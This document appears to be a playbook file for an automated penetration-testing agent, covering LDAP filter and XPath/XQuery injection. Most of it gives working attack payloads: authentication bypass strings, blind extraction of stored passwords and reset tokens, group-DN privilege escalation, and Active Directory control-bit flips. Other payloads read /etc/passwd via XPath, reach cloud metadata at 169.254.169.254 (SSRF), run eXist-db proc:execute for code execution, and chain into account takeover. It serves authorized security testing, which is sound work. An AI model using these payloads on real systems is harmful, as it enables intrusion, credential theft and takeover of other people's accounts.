---
name: ldap_xpath_injection
description: LDAP filter and XPath/XQuery injection — auth bypass, group-DN escalation, blind attribute extraction
class: ldap_xpath_injection
tier: conditional
display_name: LDAP & XPath Injection (Directory/Query Language Injection)
cwe:
- 90
- 643
keywords:
- ldap injection
- xpath injection
- ldap
- xpath
triggers:
- ldap
- xpath
- directory search
- active directory
- xml query
- xml database
closure: directory and XML queries parameterize or escape filter metacharacters on every reachable path, or injection is proven
---
# LDAP & XPath Injection

## When this applies

- Login or SSO against Active Directory, OpenLDAP, 389 Directory, or eDirectory — especially "enterprise" editions of Jenkins, GitLab, Jira, Confluence, Grafana, SonarQube, Zabbix, OpenVPN, and pfSense.
- Directory search: employee lookup, autocomplete, "does this email exist", invite-by-email, org-chart widgets. Parameters named `q`, `cn`, `mail`, `uid`, `samAccountName`, `ou`, `filter`.
- Group or role checks built from a DN: `memberOf=cn=<input>,ou=groups,dc=corp`.
- Account-state predicates: `(!(userAccountControl:1.2.840.113556.1.4.803:=2))` to exclude disabled users.
- XML-backed user stores, SAML attribute mapping, SOAP gateways, config search, and Java/.NET `XPathExpression` / `XPathNavigator` code with string concatenation.
- XML databases and query endpoints: eXist-db, BaseX, MarkLogic — XQuery injection, not XPath.

## Mature-program reality

Most 2024-2026 stacks use `ldap3`/`python-ldap` with `escape_filter_chars`, Spring `LdapQueryBuilder`, or `DirContext.search` with a prepared filter — those are safe. What survives:

1. **Password checked *inside* the filter instead of via bind.** `(&(uid=%s)(userPassword=%s))` compares the attribute, so `*` as the password authenticates every account. This is the single highest-yield LDAP finding and it is invisible to any scanner that only sends `'` and `)(`.
2. **Incomplete escaping.** Applications escape `(`, `)`, `*` but not `\` — so `\2a` arrives as a literal `*` after the server decodes it. Escaping applied *before* concatenation, or to the username but not the password, produces the same gap.
3. **Group DN interpolation.** `memberOf=cn=%s,ou=groups` lets you close the DN and inject an alternative branch, escalating to any group without touching the user object.
4. **AD bitwise matching rules.** `userAccountControl:1.2.840.113556.1.4.803:=2` is the "disabled" bit; injecting it flips the predicate rather than the value.
5. **XPath 2.0/XQuery reach.** Saxon exposes `doc()`, `unparsed-text()`, and `collection()` inside a "safe" XML search; eXist-db exposes `util:eval`, `file:read-text`, and `proc:execute`. A boolean XPath injection becomes file read and often RCE.

## Fingerprint first

| Probe | Answer | Implication |
|---|---|---|
| username `*`, password `*` | 200 + session | Filter injection, and likely password-in-filter |
| username `admin`, password `*` | 200 | Password compared in the filter — critical, no blind work needed |
| username `admin)(`, password `x` | 500 naming `InvalidSearchFilterException` | Concatenation confirmed, escaping absent |
| username `admin)(`, password `x` | 401, same as wrong password | Filter is escaped or parameterized; stop auth work |
| username `\2a` | behaves like `*` | Backslash not escaped — the escaper is incomplete |
| `q=*` on a search route | every employee | Search filter injection |
| `q=*a*a*a*a*a*` | latency spike | Wildcard-heavy filter reaches an unindexed attribute (timing oracle) |

Error strings that name the stack: `javax.naming.directory.InvalidSearchFilterException`, `LDAPException: error code 49`, AD's `80090308: LdapErr: DSID-...`, `Invalid DN syntax`, `org.jaxen.XPathSyntaxException`, `javax.xml.xpath.XPathExpressionException`, `System.Xml.XPath.XPathException`.

## Test ladder

**Rung 1 — wildcard (2 requests).** `*` and `x` in the username field with a fixed wrong password. Oracle: `*` returns a different status or body than `x`. If `*` authenticates, stop the ladder — you already have the finding. If both return the same generic 401, the app binds with the supplied password and filters are irrelevant to auth; go to rung 4.

**Rung 2 — balance (2 requests).** `admin)(` vs `admin(`. Oracle: unbalanced input produces a parse error while balanced produces a normal 401. A 500 on `)(` is the cheapest proof that the string is concatenated into the filter.

**Rung 3 — auth bypass with structure (3 requests).** For `(&(uid=%s)(userPassword=%s))`, the canonical pair:

```
username = *)(uid=*))(|(uid=*
password = *
```

This closes the `uid` value, terminates the AND, and appends an OR that matches anything. The false control is the same shape with `uid=nonexistent` — it must fail. For `(|(uid=%s)(mail=%s))` the shape is `*)(uid=*))(|(uid=*`. For a filter ending in `(objectClass=person)`, use `*)(objectClass=*))(|(objectClass=*`.

**Rung 4 — password-in-filter confirmation.** Send `admin` with password `*`, then `admin` with password `admin`. If `*` succeeds and the real password also succeeds, the password is compared as an attribute. If only the real password succeeds, the app binds — auth injection is dead, but search injection may not be.

**Rung 5 — blind attribute extraction (the real work).** A search endpoint returning match/no-match is an oracle over *records*, not attributes. To target one object, inject the object selector and the predicate together:

```
q = *)(uid=admin)(description=a*
q = *)(uid=admin)(description=b*
```

Oracle: result count or "no results" changes. Walk the prefix one character at a time; binary-search the charset with `(description=[a-m]*)` where the server supports ranges. This is how you recover a `description` field that holds a temporary password, or an `info`/`comment` attribute holding a reset token.

**Rung 6 — group and DN injection.** Where the app builds `memberOf=cn=%s,ou=groups,dc=corp`, inject `*)(|(cn=admins)(cn=*` to satisfy the membership check with any group, or close the DN entirely with `,dc=corp)(|(memberOf=*`. Oracle: access to an admin-only page as a non-admin. This is vertical escalation with no credential theft.

**Rung 7 — AD control bits.** Append `)(userAccountControl:1.2.840.113556.1.4.803:=2` to disable the "account is enabled" predicate, or `)(!(lockoutTime=*))` to ignore lockout. Oracle: a disabled or locked account authenticates.

**Rung 8 — XPath boolean, then blind.**

```
' or '1'='1
' or 1=1 or ''='
x' or name()='username' or 'x'='y
```

Blind: `' or substring(//user[1]/password,1,1)='a' and '1'='1`. Size the store first with `' or count(//user)>0 and '1'='1` — it tells you whether you are querying one node or ten thousand.

**Rung 9 — XPath 2.0 and XQuery reach.** When the engine is Saxon (a `net.sf.saxon` class in an error trace is the tell):

```
' or doc('file:///etc/passwd') or '1'='1
' or unparsed-text('file:///etc/passwd') or '1'='1
' or doc('http://169.254.169.254/latest/meta-data/') or '1'='1
```

For eXist-db, `util:eval('...')`, `file:read-text('/etc/passwd')`, `system:get-version()`, and `proc:execute('id')` when the modules are enabled. These turn an XML search box into arbitrary file read and SSRF.

### Non-obvious techniques

- **Backslash under-escaping.** If `*` is blocked but `\2a` behaves as a wildcard, the escaper handles `*` and not `\`. Send `\28` and `\29` for parentheses too — this reconstructs full filter syntax from an input that looks escaped.
- **NUL truncation.** `%00` in a Java or PHP LDAP path terminates the C string before the app's suffix, so `admin%00)(...` becomes just `admin`. Test only where the stack is old; it is dead on modern JDKs.
- **Escape-order bug.** If the app escapes after concatenation, it escapes your payload *and* its own parentheses, producing a filter that errors. A 500 on `)(` but a 200 on `*` means escaping happens too late — the wildcard still works.
- **DN injection as privilege escalation.** `memberOf` and `groupDN` parameters are authorization inputs, not identity inputs. A tenant admin who can set a group DN can often point it at an admin group.
- **XPath `name()` oracle.** `x' or name()='username' or 'x'='y` confirms the node name without knowing the schema — useful when the document structure is unknown.

### Stop rules

- `*` and `)(` both return the same generic error, and a correct password also fails with `*` → the app binds and escapes. Auth injection is dead; move to search endpoints or stop.
- Every payload returns `401` with no timing or body difference and the server is AD behind an LDAP proxy → the proxy normalizes filters. Stop.
- XPath returns `XPathExpressionException` for every input including valid ones → the query is compiled, not concatenated. Stop.
- XQuery endpoint returns `Permission denied` for `file:` and `proc:` → modules are disabled; only data extraction remains.

## Verification discipline

- **Baseline** is a wrong password (`admin` / `wrongpassword`) returning 401 with the same body as an unknown user.
- **True** is `admin` / `*` returning 200 *and* a session artifact. **False** is `nonexistent` / `*` returning 401. The pair proves the filter, not just a wildcard.
- A 500 on `)(` proves concatenation, not bypass. Do not file it as authentication bypass.
- For blind extraction: the wrong-prefix control (`description=zzz*`) must return the negative result on every iteration.
- For group-DN escalation: show the same session before and after — a non-admin principal reaching an admin-only route, with the response body as evidence.
- For XPath file read: the file content itself, not an error naming the path. Pair with `verify_canary_or_math(signature_type="etc_passwd")` when the body contains it.

## Evidence to file

- Exchange IDs for baseline, true, and false, plus the exact raw filter fragment you injected (not just the parameter value).
- Which component built the filter: app code path, plugin, or SSO connector — the fix differs per component.
- For password-in-filter: both the `*` success and the correct-password success, showing the comparison is on the attribute.
- For blind extraction: recovered prefix, request count, final value.
- For group escalation: principal pair, the admin-only route, and both responses.
- For XPath 2.0: the resolved file content or the metadata response body, with the URL that produced it.

## Dead ends

- `' or '1'='1` against an LDAP filter — wrong syntax family; it will never parse.
- `*)(uid=*` against an app that uses `DirContext.search` with `{0}` placeholders — parameterized, no concatenation.
- NUL truncation on JDK 8+ and PHP 8+ — the string is length-tracked, not NUL-terminated.
- LDAP injection into a bind DN (`cn=%s,dc=corp`) with a fixed password — you can move the bind target but cannot authenticate without a credential.
- XPath injection where the query is compiled once and bound with `XPathVariableResolver` — the variable is data.
- `count(//user)` returning `0` on every payload — the document is empty or the query is on a different tree; stop probing.

## Chain opportunities

| Primitive | Chains into |
|---|---|
| `ldap_auth_bypass` | session for any user → `broken_function_level_authorization` |
| `ldap_password_in_filter` | login as every account, including service accounts → `account_takeover` |
| `ldap_group_dn_injection` | vertical escalation to admin group → admin console access |
| `ldap_blind_extract` of `description`/`info` | temporary password or reset token → `account_takeover` |
| `xpath_2_file_read` | `.env`, `web.config`, SSH keys → `ssrf` to metadata, `rce` via key reuse |
| `xquery_eval` | `file:read-text` + `proc:execute` → direct `rce` on the XML host |

Record `ldap_filter_injection`, `ldap_password_in_filter`, `ldap_group_injection`, `xpath_boolean`, and `xpath_2_file_read` with the exact parameter and filter fragment. The group-DN primitive is worth recording even when it only reaches a low-privilege group — group nesting frequently closes the gap one hop later.
